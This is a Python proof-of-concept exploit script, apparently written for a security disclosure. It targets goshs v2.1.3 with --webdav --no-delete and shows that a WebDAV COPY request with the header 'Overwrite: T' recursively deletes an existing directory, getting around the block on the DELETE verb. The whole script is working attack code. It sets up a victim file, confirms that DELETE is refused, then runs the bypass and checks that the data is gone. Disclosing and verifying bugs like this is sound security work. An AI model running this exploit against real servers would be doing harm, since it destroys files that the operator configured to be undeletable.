#!/usr/bin/env python3
"""goshs v2.1.3 --webdav --no-delete bypass: WebDAV COPY/MOVE with
"Overwrite: T" makes golang.org/x/net/webdav call FileSystem.RemoveAll() on the
destination, recursively deleting existing files/directories although the
DELETE verb is blocked by the GHSA-3whc-qvhv-xqjp fix (wdGuard)."""
import sys, uuid, urllib.request, urllib.error, urllib.parse

def req(method, url, data=None, headers=None):
    r = urllib.request.Request(url, data=data, method=method, headers=headers or {})
    try:
        with urllib.request.urlopen(r, timeout=15) as resp:
            return resp.status, resp.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()

def fail(msg):
    print("FAIL:", msg); print("PROOF: FAILED"); sys.exit(1)

def main():
    if len(sys.argv) < 2:
        fail("usage: proof.py http://127.0.0.1:8000 [webdav_url]")
    http_base = sys.argv[1].rstrip("/")
    if len(sys.argv) > 2:
        dav = sys.argv[2].rstrip("/")
    else:
        u = urllib.parse.urlsplit(http_base)
        dav = "%s://%s:8001" % (u.scheme, u.hostname)
    tag = uuid.uuid4().hex[:8]
    d = "%s/victimdir_%s" % (dav, tag)
    victim = d + "/precious.txt"
    junk = "%s/junk_%s.txt" % (dav, tag)
    try:
        # Setup: uploads are allowed under --no-delete
        s, _ = req("MKCOL", d + "/");                       print("MKCOL victim dir ->", s)
        if s != 201: fail("could not create directory")
        s, _ = req("PUT", victim, b"precious data\n");    print("PUT victim file ->", s)
        if s not in (200, 201, 204): fail("could not create victim file")
        s, _ = req("PUT", junk, b"junk\n");               print("PUT junk file ->", s)
        if s not in (200, 201, 204): fail("could not create junk file")

        # Control: deletion is denied (WebDAV DELETE and HTTP DELETE)
        s1, _ = req("DELETE", victim);                    print("control WebDAV DELETE file ->", s1)
        s2, _ = req("DELETE", d + "/");                   print("control WebDAV DELETE dir  ->", s2)
        s3, _ = req("DELETE", http_base + "/victimdir_%s/precious.txt" % tag)
        print("control HTTP DELETE file   ->", s3)
        if s1 != 403 or s2 != 403 or 200 <= s3 < 300:
            fail("server does not enforce --no-delete on DELETE (wrong setup?)")
        s, body = req("GET", victim)
        if s != 200 or body != b"precious data\n":
            fail("victim missing after control")
        print("control: victim still present -> --no-delete holds for DELETE")

        # Gap: COPY with Overwrite: T onto the existing directory
        s, _ = req("COPY", junk, headers={"Destination": d, "Overwrite": "T"})
        print("COPY junk -> victimdir (Overwrite: T) ->", s)
        if s not in (201, 204): fail("COPY rejected")
        s, _ = req("GET", victim);                        print("GET victim after COPY ->", s)
        s2, body = req("GET", d)
        print("GET victimdir after COPY ->", s2, body[:20])
        if s == 404 and s2 == 200 and body == b"junk\n":
            print("GAP: directory and the file in it were deleted despite --no-delete")
            print("PROOF: OK"); sys.exit(0)
        fail("victim not deleted")
    except (urllib.error.URLError, OSError) as e:
        fail("network error: %r" % e)

main()
